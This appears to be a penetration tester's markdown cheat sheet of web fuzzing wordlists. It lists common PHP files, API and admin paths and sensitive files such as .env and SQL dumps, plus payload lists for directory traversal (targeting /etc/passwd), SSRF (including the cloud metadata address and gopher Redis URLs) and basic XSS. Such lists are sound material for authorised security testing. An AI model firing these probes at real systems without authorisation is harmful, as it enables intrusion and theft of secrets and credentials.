# 🎯 Custom Fuzzing Wordlists

## PHP Files
```
index.php
admin.php
login.php
config.php
setup.php
install.php
wp-admin.php
phpinfo.php
test.php
info.php
backup.php
upload.php
download.php
debug.php
api.php
ajax.php
cron.php
search.php
profile.php
register.php
reset.php
dashboard.php
panel.php
adminer.php
phpmyadmin/
```

## API Endpoints
```
/api/
/api/v1/
/api/v2/
/api/users
/api/login
/api/admin
/api/upload
/api/files
/api/config
/api/settings
/api/debug
/api/health
/api/status
/graphql
/graphql/console
/swagger
/swagger.json
/api-docs
/openapi.json
/.well-known/
/actuator
/actuator/health
/metrics
```

## Admin Panels
```
/admin
/admin/
/admin.php
/admin/login
/administrator
/panel
/panel/
/dashboard
/backend
/cms
/cms/admin
/system
/system/admin
/control
/manage
/manager
/settings
/config
/configuration
/setup
/install
```

## Sensitive Files
```
/.env
/.env.backup
/.env.dev
/.env.local
/.env.production
/.git/config
/.git/HEAD
/robots.txt
/sitemap.xml
/crossdomain.xml
/clientaccesspolicy.xml
/.well-known/security.txt
/.DS_Store
/package.json
/composer.json
/Gemfile
/README.md
/LICENSE
/CHANGELOG.md
/backup.zip
/backup.sql
/dump.sql
/database.sql
/export.sql
/logs/
/logs/error.log
/logs/access.log
/debug.log
/error.log
```

## Directory Traversal Payloads
```
../../../etc/passwd
../../../../etc/passwd
....//....//....//....//etc/passwd
..%2f..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%252f..%252f..%252f..%252fetc%252fpasswd
/var/www/html/conf/config.php
../../../../var/www/html/conf/config.php
C:\Windows\System32\drivers\etc\hosts
../../../../../../windows/win.ini
```

## SSRF Payloads
```
http://127.0.0.1/
http://localhost/
http://0.0.0.0/
http://[::1]/
http://169.254.169.254/latest/meta-data/
http://metadata.google.internal/
http://localhost:8080/
http://localhost:3000/
http://localhost:5000/
http://localhost:8000/
http://localhost:9200/
http://localhost:27017/
gopher://127.0.0.1:6379/
dict://127.0.0.1:6379/
file:///etc/passwd
```

## XSS Payloads (Quick Tests)
```
<script>alert(1)</script>
"><script>alert(1)</script>
'><script>alert(1)</script>
</script><script>alert(1)</script>
"><img src=x onerror=alert(1)>
'><img src=x onerror=alert(1)>
<svg/onload=alert(1)>
"><svg/onload=alert(1)>
javascript:alert(1)
'-alert(1)-'
"-alert(1)-"
<details open ontoggle=alert(1)>
```
